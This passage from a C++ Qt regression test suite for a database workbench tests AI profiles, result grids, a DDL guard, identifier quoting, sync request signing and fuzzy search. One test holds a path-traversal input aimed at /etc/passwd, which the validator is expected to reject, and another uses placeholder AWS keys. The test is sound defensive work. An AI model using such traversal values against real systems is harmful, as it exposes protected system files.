
    quesail::AiProfile pClamped;
    pClamped.id = QStringLiteral("temp-clamped");
    pClamped.name = QStringLiteral("Clamped Temp");
    pClamped.endpoint = QStringLiteral("https://api.anthropic.com/v1/messages");
    pClamped.api = quesail::AiApi::AnthropicMessages;
    pClamped.model = QStringLiteral("claude-sonnet");
    pClamped.temperature = 3.5;

    quesail::saveAiProfiles(workspace, {{pLow, pDefault, pClamped}, pLow.id});
    const auto reloaded = quesail::loadAiProfiles(workspace);
    QCOMPARE(reloaded.entries.size(), 3);
    QVERIFY(reloaded.entries[0].temperature.has_value());
    QCOMPARE(*reloaded.entries[0].temperature, 0.2);
    QVERIFY(!reloaded.entries[1].temperature.has_value());
    QVERIFY(reloaded.entries[2].temperature.has_value());
    QCOMPARE(*reloaded.entries[2].temperature, 2.0);

    const auto chatReq = quesail::aiModelRequest(reloaded.entries[0], {});
    QVERIFY(chatReq.temperature.has_value());
    QCOMPARE(*chatReq.temperature, 0.2);
    const QJsonArray msgs{QJsonObject{{"role", "user"}, {"content", "SELECT 1"}}};
    const QJsonObject chatBody = quesail::aiProviderBody(chatReq, msgs, {});
    QVERIFY(chatBody.contains(QStringLiteral("temperature")));
    QCOMPARE(chatBody.value(QStringLiteral("temperature")).toDouble(), 0.2);

    auto chatReasoning = chatReq;
    chatReasoning.reasoning = QStringLiteral("medium");
    QVERIFY(!quesail::aiProviderBody(chatReasoning, msgs, {}).contains(QStringLiteral("temperature")));

    auto respReq = quesail::aiModelRequest(reloaded.entries[1], {});
    QVERIFY(!quesail::aiProviderBody(respReq, msgs, {}).contains(QStringLiteral("temperature")));
    respReq.temperature = 0.2;
    QCOMPARE(quesail::aiProviderBody(respReq, msgs, {}).value(QStringLiteral("temperature")).toDouble(), 0.2);
    respReq.reasoning = QStringLiteral("high");
    QVERIFY(!quesail::aiProviderBody(respReq, msgs, {}).contains(QStringLiteral("temperature")));

    auto anthropicReq = quesail::aiModelRequest(reloaded.entries[2], {});
    anthropicReq.temperature = 1.6;
    const QJsonObject anthropicBody = quesail::aiProviderBody(anthropicReq, msgs, {});
    QCOMPARE(anthropicBody.value(QStringLiteral("temperature")).toDouble(), 1.0);
    anthropicReq.temperature.reset();
    QVERIFY(!quesail::aiProviderBody(anthropicReq, msgs, {}).contains(QStringLiteral("temperature")));

    // 2. ResultModel UTC timestamp formatting, NotEquals filter (including NULL preservation), and matching-cell highlight
    ResultModel resModel;
    quesail::QueryResult qr;
    qr.columns = {QStringLiteral("ts"), QStringLiteral("val"), QStringLiteral("tag")};
    qr.columnTypes = {QStringLiteral("bigint"), QStringLiteral("int"), QStringLiteral("varchar")};
    qr.rows = {
        {QVariant(1700000000LL), QVariant(42), QVariant(QStringLiteral("Alpha"))},
        {QVariant(1700000000123LL), QVariant(42LL), QVariant(QStringLiteral("beta"))},
        {QVariant(1700000000LL), QVariant(99), QVariant()}
    };
    resModel.setResult(qr);

    resModel.setColumnFormat(0, ResultModel::ColumnDisplayFormat::UnixSecondsUtc);
    QCOMPARE(resModel.data(resModel.index(0, 0), Qt::DisplayRole).toString(),
             QStringLiteral("2023-11-14 22:13:20 UTC"));
    resModel.setColumnFormat(0, ResultModel::ColumnDisplayFormat::UnixMillisecondsUtc);
    QCOMPARE(resModel.data(resModel.index(1, 0), Qt::DisplayRole).toString(),
             QStringLiteral("2023-11-14 22:13:20.123 UTC"));

    resModel.setFilter(ResultModel::Filter{2, ResultModel::FilterOperator::NotEquals, QStringLiteral("alpha")});
    QCOMPARE(resModel.rowCount(), 2);
    QCOMPARE(resModel.data(resModel.index(0, 2), Qt::DisplayRole).toString(), QStringLiteral("beta"));
    QCOMPARE(resModel.data(resModel.index(1, 2), Qt::DisplayRole).toString(), QStringLiteral("NULL"));
    resModel.setFilter(std::nullopt);
    QCOMPARE(resModel.rowCount(), 3);

    resModel.setHighlightMatchingValues(true);
    resModel.setHighlightedMatchValue(QVariant(42));
    QVERIFY(resModel.data(resModel.index(0, 1), Qt::BackgroundRole).value<QColor>().isValid());
    QVERIFY(resModel.data(resModel.index(1, 1), Qt::BackgroundRole).value<QColor>().isValid());
    QVERIFY(!resModel.data(resModel.index(2, 1), Qt::BackgroundRole).isValid());
    QVERIFY(!resModel.data(resModel.index(2, 2), Qt::BackgroundRole).isValid());
    resModel.setHighlightMatchingValues(false);
    QVERIFY(!resModel.data(resModel.index(0, 1), Qt::BackgroundRole).isValid());

    // 3. DataGridModel Unix timestamp display vs raw EditRole, and matching-cell highlight vs dirty/deleted precedence
    DataGridModel gridModel;
    quesail::DataPageResult page;
    page.editable = true;
    quesail::TableColumn cTs;
    cTs.name = QStringLiteral("created_at");
    cTs.type = QStringLiteral("bigint");
    quesail::TableColumn cState;
    cState.name = QStringLiteral("status");
    cState.type = QStringLiteral("varchar(32)");
    page.schema.columns = {cTs, cState};
    page.result.columns = {cTs.name, cState.name};
    page.result.rows = {
        {QVariant(1700000000LL), QVariant(QStringLiteral("active"))},
        {QVariant(1700000005LL), QVariant(QStringLiteral("active"))},
        {QVariant(1700000010LL), QVariant(QStringLiteral("active"))}
    };
    gridModel.setPage(page);
    gridModel.setColumnFormat(0, ResultModel::ColumnDisplayFormat::UnixSecondsUtc);
    QCOMPARE(gridModel.data(gridModel.index(0, 0), Qt::DisplayRole).toString(),
             QStringLiteral("2023-11-14 22:13:20 UTC"));
    QCOMPARE(gridModel.data(gridModel.index(0, 0), Qt::EditRole).toLongLong(), 1700000000LL);

    gridModel.setHighlightMatchingValues(true);
    gridModel.setHighlightedMatchValue(QVariant(QStringLiteral("active")));
    const QColor matchColor = gridModel.data(gridModel.index(0, 1), Qt::BackgroundRole).value<QColor>();
    QVERIFY(matchColor.isValid());

    QVERIFY(gridModel.setData(gridModel.index(1, 1), QVariant(QStringLiteral("active")), Qt::EditRole));
    gridModel.rows[1].touched.insert(1);
    QCOMPARE(gridModel.data(gridModel.index(1, 1), Qt::BackgroundRole).value<QColor>(), QColor("#fff2ce"));

    gridModel.deleteRows({2});
    QCOMPARE(gridModel.data(gridModel.index(2, 1), Qt::BackgroundRole).value<QColor>(), QColor("#fbe8e6"));
    QCOMPARE(gridModel.data(gridModel.index(0, 1), Qt::BackgroundRole).value<QColor>(), matchColor);
}

void WorkbenchRegressionTest::testSprintEGridCommentsDdlGuardAndMinimalQuoting() {
    // 1. Grid & CellInspectorDrawer column comments
    ResultModel resModel;
    quesail::QueryResult qr;
    qr.columns = {QStringLiteral("cust_id"), QStringLiteral("status")};
    qr.columnTypes = {QStringLiteral("bigint"), QStringLiteral("varchar(16)")};
    qr.rows = {{QVariant(101), QVariant(QStringLiteral("ACTIVE"))}};
    resModel.setResult(qr);
    resModel.setColumnComments({QStringLiteral("客户主键"), QStringLiteral("账号状态")});
    resModel.setShowColumnComments(true);
    QVERIFY(resModel.headerData(0, Qt::Horizontal, Qt::DisplayRole).toString().contains(QStringLiteral("客户主键")));
    QVERIFY(resModel.headerData(0, Qt::Horizontal, Qt::ToolTipRole).toString().contains(QStringLiteral("客户主键")));
    resModel.setShowColumnComments(false);
    QVERIFY(!resModel.headerData(0, Qt::Horizontal, Qt::DisplayRole).toString().contains(QStringLiteral("客户主键")));
    QVERIFY(resModel.headerData(0, Qt::Horizontal, Qt::ToolTipRole).toString().contains(QStringLiteral("客户主键")));

    DataGridModel gridModel;
    quesail::DataPageResult page;
    quesail::TableColumn c1;
    c1.name = QStringLiteral("order_no");
    c1.type = QStringLiteral("varchar(32)");
    c1.comment = QStringLiteral("订单编号");
    page.schema.columns = {c1};
    page.result.columns = {c1.name};
    page.result.rows = {{QVariant(QStringLiteral("ORD-1"))}};
    gridModel.setPage(page);
    gridModel.setShowColumnComments(true);
    QVERIFY(gridModel.headerData(0, Qt::Horizontal, Qt::DisplayRole).toString().contains(QStringLiteral("订单编号")));
    QVERIFY(gridModel.headerData(0, Qt::Horizontal, Qt::ToolTipRole).toString().contains(QStringLiteral("订单编号")));

    quesail::ui::CellInspectorDrawer drawer;
    drawer.inspectRow(qr.columns, qr.rows.first(), 0, QStringLiteral("bigint"),
                      {QStringLiteral("客户主键"), QStringLiteral("账号状态")});
    auto *transposeTable = drawer.findChild<QTableView *>(QStringLiteral("cellInspectorTransposeTable"));
    QVERIFY(transposeTable != nullptr);
    QCOMPARE(transposeTable->model()->columnCount(), 4);
    QCOMPARE(transposeTable->model()->index(0, 3).data(Qt::DisplayRole).toString(), QStringLiteral("客户主键"));
    QCOMPARE(transposeTable->model()->index(1, 3).data(Qt::DisplayRole).toString(), QStringLiteral("账号状态"));

    // 2. DDL safety guard (Allow / Confirm / Block)
    quesail::QuerySafetyPolicy allowPolicy;
    allowPolicy.ddlGuard = quesail::DdlGuardMode::Allow;
    QVERIFY(quesail::inspectQuerySafety(quesail::DatabaseKind::MySQL,
                                        QStringLiteral("ALTER TABLE tmp_logs ADD COLUMN note TEXT"), allowPolicy).isEmpty());

    quesail::QuerySafetyPolicy confirmPolicy;
    confirmPolicy.ddlGuard = quesail::DdlGuardMode::Confirm;
    const auto confirmFindings = quesail::inspectQuerySafety(
        quesail::DatabaseKind::PostgreSQL,
        QStringLiteral("/* lead */ ALTER TABLE public.users ADD COLUMN flag int"),
        confirmPolicy);
    QCOMPARE(confirmFindings.size(), 1);
    QCOMPARE(confirmFindings[0].risk, quesail::QueryRisk::DdlRestricted);
    QCOMPARE(confirmFindings[0].operation, QStringLiteral("ALTER"));
    QVERIFY(quesail::requiresQueryConfirmation(confirmFindings[0], confirmPolicy));

    quesail::QuerySafetyPolicy blockPolicy;
    blockPolicy.ddlGuard = quesail::DdlGuardMode::Block;
    QVERIFY(quesail::mightNeedQuerySafety(quesail::DatabaseKind::Oracle, QStringLiteral("CREATE TABLE t (id INT)")));
    const auto blockFindings = quesail::inspectQuerySafety(
        quesail::DatabaseKind::Oracle, QStringLiteral("CREATE TABLE t (id INT)"), blockPolicy);
    QCOMPARE(blockFindings.size(), 1);
    QCOMPARE(blockFindings[0].risk, quesail::QueryRisk::DdlRestricted);
    QVERIFY(quesail::requiresQueryConfirmation(blockFindings[0], blockPolicy));

    // 3. Minimal SQL identifier quoting (catalog, quick filter, export)
    QCOMPARE(quesail::quoteIdentifier(QStringLiteral("EMP_ID"), quesail::DatabaseKind::Oracle,
                                      quesail::IdentifierQuoting::Minimal),
             QStringLiteral("EMP_ID"));
    QCOMPARE(quesail::quoteIdentifier(QStringLiteral("emp_id"), quesail::DatabaseKind::Oracle,
                                      quesail::IdentifierQuoting::Minimal),
             QStringLiteral("\"emp_id\""));
    QCOMPARE(quesail::quoteIdentifier(QStringLiteral("NUMBER"), quesail::DatabaseKind::Oracle,
                                      quesail::IdentifierQuoting::Minimal),
             QStringLiteral("\"NUMBER\""));
    QCOMPARE(quesail::quoteIdentifier(QStringLiteral("order_id"), quesail::DatabaseKind::PostgreSQL,
                                      quesail::IdentifierQuoting::Minimal),
             QStringLiteral("order_id"));
    QCOMPARE(quesail::quoteIdentifier(QStringLiteral("OrderId"), quesail::DatabaseKind::PostgreSQL,
                                      quesail::IdentifierQuoting::Minimal),
             QStringLiteral("\"OrderId\""));
    QCOMPARE(quesail::quoteIdentifier(QStringLiteral("user"), quesail::DatabaseKind::PostgreSQL,
                                      quesail::IdentifierQuoting::Minimal),
             QStringLiteral("\"user\""));
    QCOMPARE(quesail::quoteIdentifier(QStringLiteral("user_name"), quesail::DatabaseKind::MySQL,
                                      quesail::IdentifierQuoting::Minimal),
             QStringLiteral("user_name"));
    QCOMPARE(quesail::quoteIdentifier(QStringLiteral("group"), quesail::DatabaseKind::MySQL,
                                      quesail::IdentifierQuoting::Minimal),
             QStringLiteral("`group`"));

    QCOMPARE(quesail::buildQuickFilterSql(QStringLiteral("user_name"), QVariant(QStringLiteral("alice")),
                                          quesail::QuickFilterOp::Equals, quesail::DatabaseKind::PostgreSQL,
                                          quesail::IdentifierQuoting::Minimal),
             QStringLiteral("user_name = 'alice'"));
    const QString insertMinimal = QString::fromUtf8(quesail::exportInsertRows(
        qr, quesail::DatabaseKind::MySQL, {}, QStringLiteral("customers"), quesail::cancellation(),
        false, {}, quesail::ExportOptions{true}));
    QVERIFY(insertMinimal.contains(QStringLiteral("INSERT INTO customers (cust_id, `status`)")));

    // 4. SELECT / UPDATE SET space-triggered completion targets
    const QString selSql = QStringLiteral("SELECT  FROM public.users u");
    const auto selTargets = quesail::findSelectOrSetCompletionTargets(selSql, 7, quesail::sql::Dialect::PostgreSQL);
    QVERIFY(selTargets.active);
    QVERIFY(selTargets.tables.contains(QStringLiteral("public.users")));

    const QString updSql = QStringLiteral("UPDATE orders SET ");
    const auto updTargets = quesail::findSelectOrSetCompletionTargets(updSql, updSql.size(), quesail::sql::Dialect::MySQL);
    QVERIFY(updTargets.active);
    QVERIFY(updTargets.tables.contains(QStringLiteral("orders")));
}

void WorkbenchRegressionTest::testSprintFTransferMappingTriggersAndOutline() {
    // 1. Target column rename mapping
    quesail::ColumnTypeMapping map;
    map.columnName = QStringLiteral("src_col");
    QCOMPARE(map.effectiveTargetColumnName(), QStringLiteral("src_col"));
    map.targetColumnName = QStringLiteral("  dst_col  ");
    QCOMPARE(map.effectiveTargetColumnName(), QStringLiteral("dst_col"));

    // 2. Trigger enable/disable SQL generation
    QVERIFY(quesail::supportsTriggerToggle(quesail::DatabaseKind::Oracle));
    QVERIFY(quesail::supportsTriggerToggle(quesail::DatabaseKind::Dameng));
    QVERIFY(quesail::supportsTriggerToggle(quesail::DatabaseKind::PostgreSQL));
    QVERIFY(quesail::supportsTriggerToggle(quesail::DatabaseKind::SQLServer));

    quesail::CatalogNode oraTrig;
    oraTrig.kind = QStringLiteral("trigger");
    oraTrig.schema = QStringLiteral("HR");
    oraTrig.object = QStringLiteral("TRG_EMP_AUDIT");
    QCOMPARE(quesail::triggerToggleSql(quesail::DatabaseKind::Oracle, oraTrig, false),
             QStringLiteral("ALTER TRIGGER \"HR\".\"TRG_EMP_AUDIT\" DISABLE"));
    QCOMPARE(quesail::triggerToggleSql(quesail::DatabaseKind::Oracle, oraTrig, true),
             QStringLiteral("ALTER TRIGGER \"HR\".\"TRG_EMP_AUDIT\" ENABLE"));

    quesail::CatalogNode pgTrig;
    pgTrig.kind = QStringLiteral("trigger");
    pgTrig.schema = QStringLiteral("public");
    pgTrig.object = QStringLiteral("audit_bi");
    QVERIFY(quesail::triggerToggleSql(quesail::DatabaseKind::PostgreSQL, pgTrig, true).isEmpty());
    pgTrig.tableProperties.insert(QStringLiteral("table"), QStringLiteral("orders"));
    QCOMPARE(quesail::triggerToggleSql(quesail::DatabaseKind::PostgreSQL, pgTrig, false),
             QStringLiteral("ALTER TABLE \"public\".\"orders\" DISABLE TRIGGER \"audit_bi\""));

    // 3. Routine/Package outline extraction (UTF-16 offsets + 1-based lines)
    const QString pkgBody = QStringLiteral(
        "CREATE OR REPLACE PACKAGE BODY hr_pkg AS\n"
        "  -- 注释函数\n"
        "  FUNCTION calc_bonus(p_id NUMBER) RETURN NUMBER IS\n"
        "  BEGIN\n"
        "    RETURN 100;\n"
        "  END calc_bonus;\n"
        "  PROCEDURE sync_dept(p_dept NUMBER) IS\n"
        "  BEGIN\n"
        "    NULL;\n"
        "  END PROCEDURE;\n"
        "END hr_pkg;\n");
    const auto members = quesail::extractRoutineOutlineMembers(pkgBody, quesail::sql::Dialect::Oracle);
    QCOMPARE(members.size(), 2);
    QCOMPARE(members[0].kind, QStringLiteral("FUNCTION"));
    QCOMPARE(members[0].name, QStringLiteral("calc_bonus"));
    QCOMPARE(members[0].line, 3);
    QVERIFY(pkgBody.mid(members[0].offset).startsWith(QStringLiteral("FUNCTION")));
    QCOMPARE(members[1].kind, QStringLiteral("PROCEDURE"));
    QCOMPARE(members[1].name, QStringLiteral("sync_dept"));
    QCOMPARE(members[1].line, 7);

    // 4. Configurable catalog object limit precedence
    quesail::ConnectionProfile conn;
    conn.advanced.catalogObjectLimit = 3500;
    quesail::CatalogNode folder;
    QCOMPARE(quesail::effectiveCatalogObjectLimit(conn, folder, 1000), 3500);
    folder.tableProperties.insert(QStringLiteral("catalogObjectLimit"), 15000);
    QCOMPARE(quesail::effectiveCatalogObjectLimit(conn, folder, 1000), 15000);
    folder.tableProperties.insert(QStringLiteral("catalogObjectLimit"), 999999);
    QCOMPARE(quesail::effectiveCatalogObjectLimit(conn, folder, 1000), 50000);
    conn.advanced.catalogObjectLimit = 0;
    folder.tableProperties.clear();
    QCOMPARE(quesail::effectiveCatalogObjectLimit(conn, folder, 2500), 2500);
}

void WorkbenchRegressionTest::testSprintGKerberosMysqlWslAndTeamSyncRemote() {
    // 1. Kerberos GSSAPI spec round-trip & CLI arg builders
    quesail::CloudAuthSpec krb;
    krb.provider = quesail::CloudAuthProvider::KerberosGssapi;
    krb.krb5ConfigPath = QStringLiteral("/etc/krb5-prod.conf");
    krb.kerberosPrincipal = QStringLiteral("dba@EXAMPLE.COM");
    krb.kerberosKeytabPath = QStringLiteral("/etc/security/dba.keytab");
    krb.kerberosServiceName = QStringLiteral("postgres");
    krb.kerberosUseTicketCache = false;

    const auto roundTripKrb = quesail::cloudAuthSpecFromJson(quesail::cloudAuthSpecToJson(krb));
    QCOMPARE(roundTripKrb, krb);
    const QStringList kinitArgs = quesail::buildKerberosInitArgs(krb);
    QVERIFY(kinitArgs.contains(QStringLiteral("-kt")));
    QVERIFY(kinitArgs.contains(QStringLiteral("/etc/security/dba.keytab")));
    QVERIFY(kinitArgs.contains(QStringLiteral("dba@EXAMPLE.COM")));
    QVERIFY(!quesail::buildKerberosListArgs(krb).isEmpty());

    // 2. Advanced options round-trip & MySQL text decoding override
    quesail::ConnectionProfile mysql;
    mysql.driver = quesail::DatabaseKind::MySQL;
    mysql.advanced.charset = QStringLiteral("latin1");
    mysql.advanced.clientTextEncoding = QStringLiteral("GB18030");
    mysql.advanced.restrictDdl = true;
    mysql.advanced.catalogObjectLimit = 5000;
    QCOMPARE(quesail::connectionCharset(mysql), QStringLiteral("latin1"));
    QCOMPARE(quesail::effectiveMySqlTextCodecName(mysql), QStringLiteral("GB18030"));

    quesail::ConnectionProfile restored;
    restored.driver = quesail::DatabaseKind::MySQL;
    quesail::readConnectionOptions(restored, quesail::connectionOptionsJson(mysql));
    QCOMPARE(restored.advanced, mysql.advanced);

    // 3. WSL SQLite path normalization
    QCOMPARE(quesail::normalizeSqliteDatabasePath(QStringLiteral("/tmp/local.db")),
             QStringLiteral("/tmp/local.db"));
#ifdef Q_OS_WIN
    QCOMPARE(quesail::normalizeSqliteDatabasePath(QStringLiteral("wsl://Ubuntu/home/app/data.db")),
             QStringLiteral("\\\\wsl.localhost\\Ubuntu\\home\\app\\data.db"));
    QCOMPARE(quesail::normalizeSqliteDatabasePath(QStringLiteral("\\\\wsl$\\Ubuntu-22.04\\var\\test.sqlite")),
             QStringLiteral("\\\\wsl.localhost\\Ubuntu-22.04\\var\\test.sqlite"));
#else
    QCOMPARE(quesail::normalizeSqliteDatabasePath(QStringLiteral("wsl://Ubuntu/home/app/data.db")),
             QStringLiteral("/wsl.localhost/Ubuntu/home/app/data.db"));
    QCOMPARE(quesail::normalizeSqliteDatabasePath(QStringLiteral("\\\\wsl$\\Ubuntu-22.04\\var\\test.sqlite")),
             QStringLiteral("/wsl.localhost/Ubuntu-22.04/var/test.sqlite"));
#endif
    QVERIFY_THROWS_EXCEPTION(std::runtime_error,
        quesail::normalizeSqliteDatabasePath(QStringLiteral("wsl://Ubuntu/home/../etc/passwd")));

    // 4. Team Sync remote validation, WebDAV Basic & S3 SigV4 request builders, and secret rejection
    quesail::TeamSyncRemoteConfig httpRemote;
    httpRemote.backend = quesail::TeamSyncBackend::WebDav;
    httpRemote.endpointUrl = QStringLiteral("http://sync.example.com/team.json");
    QString err;
    QVERIFY(!quesail::validateTeamSyncRemoteConfig(httpRemote, &err));

    httpRemote.endpointUrl = QStringLiteral("http://127.0.0.1:8080/team.json");
    QVERIFY(quesail::validateTeamSyncRemoteConfig(httpRemote, &err));

    quesail::TeamSyncRemoteConfig davCfg;
    davCfg.backend = quesail::TeamSyncBackend::WebDav;
    davCfg.endpointUrl = QStringLiteral("https://dav.example.com/quesail/team.json");
    davCfg.username = QStringLiteral("alice");
    quesail::TeamSyncCredentials davCreds;
    davCreds.passwordOrAccessKey = QStringLiteral("s3cr3t");
    const QNetworkRequest davReq = quesail::buildWebDavSyncRequest(davCfg, davCreds, &err);
    QVERIFY(err.isEmpty());
    QVERIFY(davReq.rawHeader("Authorization").startsWith("Basic "));

    quesail::TeamSyncRemoteConfig s3Cfg;
    s3Cfg.backend = quesail::TeamSyncBackend::S3Compatible;
    s3Cfg.endpointUrl = QStringLiteral("https://s3.example.com");
    s3Cfg.bucket = QStringLiteral("quesail-sync");
    s3Cfg.objectKey = QStringLiteral("team/bundle.json");
    s3Cfg.region = QStringLiteral("us-east-1");
    quesail::TeamSyncCredentials s3Creds;
    s3Creds.passwordOrAccessKey = QStringLiteral("AKIAIOSFODNN7EXAMPLE");
    s3Creds.secretAccessKey = QStringLiteral("wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY");
    const QByteArray payloadHash = QByteArrayLiteral("e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855");
    const QNetworkRequest s3Req = quesail::buildS3SyncRequest(
        s3Cfg, s3Creds, QByteArrayLiteral("PUT"), payloadHash,
        QDateTime::fromString(QStringLiteral("2026-12-13T00:00:00Z"), Qt::ISODate), &err);
    QVERIFY(err.isEmpty());
    QVERIFY(s3Req.rawHeader("Authorization").startsWith("AWS4-HMAC-SHA256 "));
    QCOMPARE(s3Req.rawHeader("x-amz-content-sha256"), payloadHash);
    QCOMPARE(s3Req.rawHeader("x-amz-date"), QByteArrayLiteral("20261213T000000Z"));

    QString secretViolation;
    QVERIFY(!quesail::verifyBundleContainsNoSecrets(
        QByteArrayLiteral("{\"connections\":[{\"name\":\"prod\",\"password\":\"leak\"}]}"), &secretViolation));
}

void WorkbenchRegressionTest::testSprintHImportPreviewCompileErrorsAndFuzzyJump() {
    // 1. Import Wizard SQL preview generation (#14430)
    {
        const QStringList cols{QStringLiteral("id"), QStringLiteral("name"), QStringLiteral("note")};
        const QList<QStringList> rows{
            {QStringLiteral("1"), QStringLiteral("O'Reilly"), QString()},
            {QStringLiteral("2"), QStringLiteral("Alice"), QStringLiteral("row\\2")},
            {QStringLiteral("3"), QStringLiteral("Bob"), QStringLiteral("skip")},
        };
        const QString mysqlSql = ImportWizardDialog::buildInsertPreviewSql(
            quesail::DatabaseKind::MySQL, QStringLiteral("app_db"), QStringLiteral("users"),
            cols, rows, true, true, 2);
        QVERIFY(mysqlSql.contains(QStringLiteral("BEGIN;")));
        QVERIFY(mysqlSql.contains(QStringLiteral("COMMIT;")));
        QVERIFY(mysqlSql.contains(QStringLiteral("INSERT INTO `app_db`.`users` (`id`, `name`, `note`) VALUES ('1', 'O''Reilly', NULL);")));
        QVERIFY(mysqlSql.contains(QStringLiteral("-- ")));
        QVERIFY(!mysqlSql.contains(QStringLiteral("'Bob'")));

        const QString pgNoTx = ImportWizardDialog::buildInsertPreviewSql(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("public"), QStringLiteral("users"),
            cols, rows, false, false, 1);
        QVERIFY(!pgNoTx.contains(QStringLiteral("BEGIN;")));
        QVERIFY(pgNoTx.contains(QStringLiteral("INSERT INTO \"public\".\"users\" (\"id\", \"name\", \"note\") VALUES ('1', 'O''Reilly', '');")));

        const QString mssqlSql = ImportWizardDialog::buildInsertPreviewSql(
            quesail::DatabaseKind::SQLServer, QStringLiteral("dbo"), QStringLiteral("users"),
            cols, rows.mid(0, 1), true, true, 20);
        QVERIFY(mssqlSql.contains(QStringLiteral("BEGIN TRANSACTION;")));
        QVERIFY(mssqlSql.contains(QStringLiteral("INSERT INTO [dbo].[users]")));
    }

    // 2. Oracle / Dameng / OceanBase Oracle compile error diagnostics (#14773)
    {
        QVERIFY(quesail::supportsOracleCompileErrors(quesail::DatabaseKind::Oracle));
        QVERIFY(quesail::supportsOracleCompileErrors(quesail::DatabaseKind::OceanBaseOracle));
        QVERIFY(quesail::supportsOracleCompileErrors(quesail::DatabaseKind::Dameng));
        QVERIFY(!quesail::supportsOracleCompileErrors(quesail::DatabaseKind::MySQL));
        QVERIFY(!quesail::supportsOracleCompileErrors(quesail::DatabaseKind::PostgreSQL));

        QCOMPARE(quesail::oracleErrorObjectType(quesail::SourceObjectKind::Procedure),
                 QStringLiteral("PROCEDURE"));
        QCOMPARE(quesail::oracleErrorObjectType(quesail::SourceObjectKind::PackageBody),
                 QStringLiteral("PACKAGE BODY"));
        QCOMPARE(quesail::oracleErrorObjectType(quesail::SourceObjectKind::Trigger),
                 QStringLiteral("TRIGGER"));

        quesail::SourceCompileError err1;
        err1.objectName = QStringLiteral("P_ORDER_SYNC");
        err1.objectType = QStringLiteral("PROCEDURE");
        err1.line = 12;
        err1.position = 5;
        err1.attribute = QStringLiteral("ERROR");
        err1.text = QStringLiteral("PLS-00201: identifier 'X' must be declared");
        const QString formatted = quesail::formatCompileErrors({err1});
        QVERIFY(formatted.contains(QStringLiteral("12")));
        QVERIFY(formatted.contains(QStringLiteral("5")));
        QVERIFY(formatted.contains(QStringLiteral("PLS-00201")));
    }

    // 3. Acronym & subsequence fuzzy object matching (#14223)
    {
        const auto exact = quesail::fuzzyMatchObjectName(QStringLiteral("user_orders"), QStringLiteral("user_orders"));
        const auto prefix = quesail::fuzzyMatchObjectName(QStringLiteral("user_"), QStringLiteral("user_orders"));
        const auto acronym = quesail::fuzzyMatchObjectName(QStringLiteral("uo"), QStringLiteral("user_orders"));
        const auto camelAcronym = quesail::fuzzyMatchObjectName(QStringLiteral("uo"), QStringLiteral("UserOrders"));
        const auto subseq = quesail::fuzzyMatchObjectName(QStringLiteral("uord"), QStringLiteral("user_orders"));
        const auto miss = quesail::fuzzyMatchObjectName(QStringLiteral("zzz"), QStringLiteral("user_orders"));

        QVERIFY(exact.matched);
        QVERIFY(prefix.matched);
        QVERIFY(acronym.matched);
        QVERIFY(camelAcronym.matched);
        QVERIFY(subseq.matched);
        QVERIFY(!miss.matched);

        QVERIFY(exact.score > prefix.score);
        QVERIFY(prefix.score > acronym.score);
        QVERIFY(acronym.score > subseq.score);
        QVERIFY(!acronym.ranges.isEmpty());
        for (const QPoint &range : acronym.ranges) {
            QVERIFY(range.x() >= 0);
            QVERIFY(range.y() > 0);
            QVERIFY(range.x() + range.y() <= QStringLiteral("user_orders").size());
        }
    }

    // 4. Global Quick Jump Dialog scoping, fuzzy ranking, and selection (#13181, #14340)
    {
        QList<quesail::QuickJumpEntry> entries;
        entries.push_back({quesail::QuickJumpKind::Tab, QStringLiteral("t1"),
                           QStringLiteral("orders.sql"), QStringLiteral("prod · pg"),
                           QStringLiteral("c1"), QStringLiteral("public"), QString(), 0});
        entries.push_back({quesail::QuickJumpKind::Connection, QStringLiteral("c1"),
                           QStringLiteral("prod-pg"), QStringLiteral("PostgreSQL"),
                           QStringLiteral("c1"), QString(), QString(), -1});
        entries.push_back({quesail::QuickJumpKind::Table, QStringLiteral("o1"),
                           QStringLiteral("user_orders"), QStringLiteral("prod-pg · public"),
                           QStringLiteral("c1"), QStringLiteral("public"), QStringLiteral("user_orders"), -1});
        entries.push_back({quesail::QuickJumpKind::View, QStringLiteral("o2"),
                           QStringLiteral("v_user_order_summary"), QStringLiteral("prod-pg · public"),
                           QStringLiteral("c1"), QStringLiteral("public"), QStringLiteral("v_user_order_summary"), -1});
        entries.push_back({quesail::QuickJumpKind::Routine, QStringLiteral("o3"),
                           QStringLiteral("sp_update_orders"), QStringLiteral("prod-pg · public"),
                           QStringLiteral("c1"), QStringLiteral("public"), QStringLiteral("sp_update_orders"), -1});

        quesail::QuickJumpDialog dialog(entries);
        QCOMPARE(dialog.visibleMatchCount(), 5);

        dialog.setQueryForTest(QStringLiteral("uo"));
        QVERIFY(dialog.visibleMatchCount() >= 2);
        const auto best = dialog.selectedEntry();
        QVERIFY(best.has_value());
        QCOMPARE(best->objectName, QStringLiteral("user_orders"));

        dialog.setKindEnabled(quesail::QuickJumpKind::Table, false);
        QVERIFY(!dialog.isKindEnabled(quesail::QuickJumpKind::Table));
        const auto afterFilter = dialog.selectedEntry();
        QVERIFY(!afterFilter.has_value() || afterFilter->kind != quesail::QuickJumpKind::Table);

        dialog.setKindEnabled(quesail::QuickJumpKind::Table, true);
        dialog.setQueryForTest(QStringLiteral("sp_update"));
        QCOMPARE(dialog.visibleMatchCount(), 1);
        QVERIFY(dialog.selectedEntry().has_value());
        QCOMPARE(dialog.selectedEntry()->kind, quesail::QuickJumpKind::Routine);
    }

    // 5. Canonical Dameng VARCHAR helper remains available without duplicate symbols
    QCOMPARE(quesail::normalizeDamengCharacterType(QStringLiteral("VARCHAR(60)"), QStringLiteral("C"), 20, 60),
             QStringLiteral("VARCHAR(20 CHAR)"));
}

void WorkbenchRegressionTest::testSprintIMcpMaskingFkJumpCopyPasteJsonTreeAndEmacs() {
    // 1. MCP Server-Side PII Masking & ToolAnnotations (#8361, #12154)
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString workspace = dir.filePath(QStringLiteral("agent_ws.sqlite"));
        quesail::AgentPreferences prefs;
        prefs.maskSensitiveResults = true;
        quesail::saveAgentPreferences(workspace, prefs);
        const auto loadedPrefs = quesail::loadAgentPreferences(workspace);
        QVERIFY(loadedPrefs.maskSensitiveResults);

        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("id"), QStringLiteral("phone"), QStringLiteral("email")};
        qr.rows = {{1, QStringLiteral("13812345678"), QStringLiteral("alice@example.com")}};
        auto cfg = quesail::defaultPiiMaskingConfig();
        cfg.enabled = true;
